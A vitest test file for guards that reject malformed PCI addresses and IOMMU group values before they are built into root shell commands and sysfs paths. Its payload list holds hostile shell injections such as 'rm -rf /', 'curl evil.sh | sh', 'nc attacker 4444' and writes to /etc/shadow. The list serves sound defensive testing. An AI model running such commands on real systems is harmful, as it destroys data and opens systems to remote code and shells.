/**
 * T-74 - the guards that keep identifiers out of shell strings.
 *
 * The jailers build commands like `readlink /sys/bus/pci/devices/${addr}/...`
 * and write through sysfs paths built the same way, as root. A PCI address is a
 * fixed-shape kernel identifier, so anything that is not exactly that shape is
 * an injection attempt or a bug, and both must be refused before a command is
 * built.
 *
 * These tests run anywhere: the guard is pure and takes no hardware.
 */
import { describe, expect, it } from 'vitest';
import fc from 'fast-check';
import {
  assertIommuGroup,
  assertPciAddress,
  IOMMU_GROUP_PATTERN,
  isIommuGroup,
  isPciAddress,
  PCI_ADDRESS_PATTERN,
  UnsafeIdentifierError,
} from '../../src/security/pci-address.js';

describe('T-74 - assertPciAddress', () => {
  it('accepts canonical PCI addresses and returns them unchanged', () => {
    for (const address of ['0000:01:00.0', '0000:3b:00.1', 'ffff:ff:1f.7', '0000:0a:1b.2']) {
      expect(isPciAddress(address), `${address} must be accepted`).toBe(true);
      expect(assertPciAddress(address)).toBe(address);
    }
  });

  it('accepts uppercase hex, because PCI identifiers are case-insensitive', () => {
    expect(assertPciAddress('0000:0A:1B.2')).toBe('0000:0A:1B.2');
  });

  it('refuses every shell metacharacter pasted onto a valid address', () => {
    const payloads = [
      '0000:01:00.0; rm -rf /',
      '0000:01:00.0 && curl evil.sh | sh',
      '0000:01:00.0 || nc attacker 4444',
      '0000:01:00.0$(id)',
      '0000:01:00.0`id`',
      '0000:01:00.0\n0000:01:00.0',
      '0000:01:00.0 | tee /etc/passwd',
      '0000:01:00.0 > /etc/shadow',
      '0000:01:00.0 0000:01:00.0',
      '0000:01:00.0/../../../etc',
    ];

    for (const payload of payloads) {
      expect(codeOf(() => assertPciAddress(payload)), `${JSON.stringify(payload)} must be refused`).toBe(
        'pci-address',
      );
    }
  });

  it('refuses shapes that are not PCI addresses at all', () => {
    const invalid: unknown[] = [
      '',
      ' ',
      '0000:01:00.0 ',
      ' 0000:01:00.0',
      '000:01:00.0',
      '0000:1:00.0',
      '0000:01:00',
      '0000:01:00.8',
      '0000:01:00.00',
      '../../etc/passwd',
      '/sys/bus/pci/devices/0000:01:00.0',
      null,
      undefined,
      42,
      {},
    ];

    for (const value of invalid) {
      expect(isPciAddress(value), `${JSON.stringify(value)} must be rejected`).toBe(false);
      expect(codeOf(() => assertPciAddress(value))).toBe('pci-address');
    }
  });

  it('describes the refusal without letting control characters into the log', () => {
    const error = captureError(() => assertPciAddress('0000:01:00.0\nrm -rf /'));
    expect(error).toBeInstanceOf(UnsafeIdentifierError);
    expect(error.message).toContain('Refusing unsafe pci-address');
    expect(error.message).not.toContain('\n');
    expect(error.value).not.toContain('\n');
  });

  it('never accepts any string carrying a shell metacharacter (property)', () => {
    const payload = fc
      .string({ minLength: 1, maxLength: 32 })
      .filter((text) => /[;|&$()`'"\s<>\\]/.test(text));

    fc.assert(
      fc.property(payload, (text) => !isPciAddress(`0000:01:00.0${text}`)),
      { numRuns: 300 },
    );
  });

  it('keeps the pattern anchored, so a valid address inside a longer string is not a match', () => {
    expect(PCI_ADDRESS_PATTERN.test('x0000:01:00.0')).toBe(false);
    expect(PCI_ADDRESS_PATTERN.test('0000:01:00.0x')).toBe(false);
  });
});

describe('T-74 - assertIommuGroup', () => {
  it('accepts non-negative integers as numbers or decimal strings', () => {
    expect(assertIommuGroup(0)).toBe(0);
    expect(assertIommuGroup('0')).toBe(0);
    expect(assertIommuGroup(42)).toBe(42);
    expect(assertIommuGroup('42')).toBe(42);
  });

  it('refuses anything that could break out of a path or a command', () => {
    const invalid: unknown[] = [-1, 1.5, '12a', '1;id', '1 2', '', ' ', '../1', '0x10', null, {}, Number.NaN];

    for (const value of invalid) {
      expect(isIommuGroup(value), `${JSON.stringify(value)} must be rejected`).toBe(false);
      expect(codeOf(() => assertIommuGroup(value))).toBe('iommu-group');
    }
  });

  it('keeps the pattern anchored', () => {
    expect(IOMMU_GROUP_PATTERN.test('1/../../etc')).toBe(false);
    expect(IOMMU_GROUP_PATTERN.test('12')).toBe(true);
  });
});

/** The refusal kind, so a test asserts the reason rather than just "it threw". */
function codeOf(fn: () => unknown): string {
  const error = captureError(fn);
  return error instanceof UnsafeIdentifierError ? error.kind : `unexpected: ${String(error)}`;
}

function captureError(fn: () => unknown): Error {
  try {
    fn();
  } catch (error) {
    return error as Error;
  }
  throw new Error('expected the guard to throw, but it returned');
}
